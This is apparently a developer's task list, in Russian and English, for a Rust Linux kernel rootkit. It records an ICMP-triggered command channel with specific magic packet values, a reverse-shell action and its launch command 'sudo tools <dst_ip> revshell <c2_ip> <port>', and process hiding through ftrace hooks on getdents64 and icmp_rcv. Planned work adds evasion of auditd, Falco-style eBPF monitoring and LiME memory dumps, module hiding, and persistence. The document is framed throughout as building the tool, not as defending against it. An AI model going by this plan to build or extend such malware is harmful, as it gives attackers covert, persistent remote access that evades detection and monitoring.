```text
+ done
- todo
! tofix

+ резолв неэкспортируемых функций ядра через `kallsyms_lookup_name` (`src/kallsyms.rs`)
+ протокол c2 с небольшим  через ICMP c определенным trigger (aka icmpsh), поэтому в конфиге предусмотрен TriggerKind (условие триггера: ICMP Echo Request (ping echo), `id=0x1955`, `checksum=0x1929` `seq=0x14XX`), XX - action, payload = data 
+ Action `1: RevSehell`: 
+ Tools: `sudo tools <dst_ip> revshell <c2_ip> <port>`, генерация и отправка ICMP Trigger пакета
+ скрытие PID: `state::add` из `call_usermodehelper` `on_init`; дети добавлятся в hidden список через `sched_process_fork`
+ фильтрация `/proc` через ftrace-хук `__x64_sys_getdents64`
+ Config: `src/config.rs` - общий файл констакт для модуля и tools
+ bindgen-биндинги (`tools/gen-bindings.sh`): ftrace, kprobe, tracepoint, pid, copy_user, umh, `__this_module`
+ ftrace-хук с `IPMODIFY`: `icmp_rcv -> hook_icmp_rcv`

- сделать icmp: `dayload = data xor const`
- остальные actions (`beacon`, `persistence`, `update`, `test_action`) оставлены заглушками `todo!()`
- переделать структуру state::HIDDEN 
- сокрытие сетевых соединений
- tracing __audit_log_start to hide from auditd
- tracing `bpf_ringbuf_output`, `bpf_ringbuf_reserve`, `bpf_ringbuf_submit`, `...` to hide from epf detection systems like falco
- сокрытие triggered процесса из `/proc/<pid>`
- сокрытие модуля из `/proc/modules`
- implement 2nd c2 controlling approach
- make `ci/cd` for building the version for specified kernel version
- hide from klogctl
- hide from memory dumping utilities like LiME
- добавить persistence механику - создание config file для подключения lkm на pci dev_event 

! `state`: пока нет очистки PID на `sched_process_exit` -> PID reuse скрывает чужой процесс)
! `FtraceHook::install`: неполный rollback при ошибке `ftrace_set_filter_ip`/`register_ftrace_function`
! `getdents64`: при ошибке `_copy_from_user`/`_copy_to_user` ret не фильтруется
```
